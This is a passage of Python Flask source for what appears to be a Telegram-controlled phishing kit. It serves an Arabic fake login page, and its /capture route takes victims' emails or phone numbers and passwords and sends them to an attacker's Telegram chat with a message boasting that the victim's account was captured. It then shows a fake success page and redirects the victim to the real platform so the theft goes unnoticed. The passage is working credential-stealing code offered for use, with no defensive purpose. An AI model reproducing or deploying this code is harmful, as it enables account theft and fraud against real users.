<style>body {{ font-family: Arial, sans-serif; margin: 0; padding: 0; min-height: 100vh; width: 100vw; display: flex; justify-content: center; align-items: center; overflow-x: hidden; background: #090d16; position: relative; }}
.blur-bg {{ position: fixed; top: -30px; left: -30px; right: -30px; bottom: -30px; background: {info['bg_blur']}; filter: blur(28px); -webkit-filter: blur(28px); z-index: -2; pointer-events: none; }}
.overlay {{ position: fixed; top: 0; left: 0; right: 0; bottom: 0; background: rgba(0, 0, 0, 0.18); z-index: -1; pointer-events: none; }}
.box {{ background: rgba(255, 255, 255, 0.12); backdrop-filter: blur(14px); -webkit-backdrop-filter: blur(14px); border: 1px solid rgba(255, 255, 255, 0.35); padding: 36px 28px; border-radius: 16px; width: 340px; max-width: 90vw; text-align: center; box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35); z-index: 1; position: relative; }}
.badge-wrap {{ width: 78px; height: 78px; margin: 0 auto 16px auto; border-radius: 18px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 70px; height: 70px; object-fit: cover; border-radius: 12px; }}
input {{ width: 100%; padding: 12px; margin-bottom: 10px; background: rgba(255, 255, 255, 0.14); color: #fff; border: 1px solid rgba(255, 255, 255, 0.45); border-radius: 8px; box-sizing: border-box; outline: none; }}
input::placeholder {{ color: rgba(255, 255, 255, 0.85); }}
button {{ width: 100%; padding: 13px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-weight: bold; font-size: 15px; cursor: pointer; margin-top: 4px; }}
.msg {{ color: #ff8a8a; font-size: 13px; display: none; margin-bottom: 10px; text-align: right; font-weight: bold; text-shadow: 0 1px 2px rgba(0, 0, 0, 0.6); }}
</style></head><body><div class="blur-bg"></div><div class="overlay"></div><div class="box">{badge_html}
<form method="POST" action="/capture" onsubmit="return validateForm()">
<p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
<p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
<input type="hidden" name="t" value="{token}"><input type="text" name="user" id="user" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
<input type="password" name="pass" id="pass" placeholder="كلمة المرور" required><button type="submit">تسجيل الدخول</button></form></div>
<script>
function validateForm() {{ var user = document.getElementById("user").value; var pass = document.getElementById("pass").value; var isValid = true; document.getElementById("err_user").style.display = "none"; document.getElementById("err_pass").style.display = "none"; var isEmail = user.includes("@"); var isPhone = /^[0-9]+$/.test(user); if (!isEmail && !isPhone) {{ document.getElementById("err_user").style.display = "block"; isValid = false; }} if (pass.length < 8) {{ document.getElementById("err_pass").style.display = "block"; isValid = false; }} return isValid; }}
</script></body></html>"""

@app.route("/capture", methods=["POST"])
def capture():
    _, _, indexes, all_items = get_runtime_data()
    token, user, pwd = request.form.get("t", ""), request.form.get("user", ""), request.form.get("pass", "")
    pkg = request.form.get("selected_pkg", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    item_info = all_items.get(page, {})
    label = item_info.get("name", page)

    msg = (
        f"💀 <b>[ 𝗖𝗔𝗣𝗧𝗨𝗥𝗘𝗗 // 𝗗𝗔𝗧𝗔 ]</b>\n"
        f"🎯 <b>تم سحب حساب الضحية!</b>\n\n"
        f"📱 الهدف: <b>{label}</b>\n"
        f"📝 المدخل: <code>{escape_html_text(user)}</code>\n"
        f"🔑 كلمة المرور: <code>{escape_html_text(pwd)}</code>"
    )
    if pkg:
        msg += f"\n📦 الباقة المختارة: <b>{escape_html_text(pkg)}</b>"

    target = data.get("chat_id")
    if target:
        try:
            bot.send_video(target, video=VICTIM_ALERT_VIDEO_URL, caption=msg[:1020], parse_mode="HTML")
        except Exception:
            try:
                bot.send_message(target, msg, parse_mode="HTML")
            except Exception:
                pass

    real_url, platform_name = item_info.get("real_url", "https://google.com"), item_info.get("short_name", label)
    done_text = "جاري شحن حسابك وتحويلك إلى" if page in indexes else "جاري تحويلك إلى"

    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><meta http-equiv="refresh" content="3;url={real_url}"><title>تم تسجيل الدخول</title>
<style>body {{ font-family: Arial, sans-serif; margin: 0; padding: 0; height: 100vh; display: flex; justify-content: center; align-items: center; background-image: url('{SUCCESS_PAGE_IMAGE}'); background-size: cover; background-position: center; background-color: #f5deb3; }}
.overlay {{ position: absolute; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0, 0, 0, 0.4); z-index: 1; }}
.success-box {{ background: rgba(255, 255, 255, 0.95); padding: 40px 30px; border-radius: 15px; box-shadow: 0 10px 30px rgba(0, 0, 0, 0.3); text-align: center; width: 300px; z-index: 2; position: relative; }}
.check {{ font-size: 60px; color: #4CAF50; margin-bottom: 15px; animation: pop 0.5s ease-in-out; }}
@keyframes pop {{ 0% {{ transform: scale(0); }} 80% {{ transform: scale(1.2); }} 100% {{ transform: scale(1); }} }}
h2 {{ margin: 0 0 10px 0; font-size: 22px; color: #333; }}
p {{ color: #666; font-size: 14px; margin: 0; }}</style></head>
<body><div class="overlay"></div><div class="success-box"><div class="check">✔</div><h2>تم تسجيل الدخول بنجاح</h2><p>{done_text} {platform_name}...</p></div></body></html>"""

BOT_MODE = load_bot_config().get("bot_mode", "open")

def start_polling():
    try:
        bot.remove_webhook()
    except Exception:
        pass
    time.sleep(1.5)
    while True:
        try:
            bot.infinity_polling(skip_pending=True, timeout=20, long_polling_timeout=20)
        except Exception as e:
            print(f"Polling error: {str(e)}")
            time.sleep(5 if "409" in str(e) or "Conflict" in str(e) else 3)

threading.Thread(target=start_polling, daemon=True).start()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
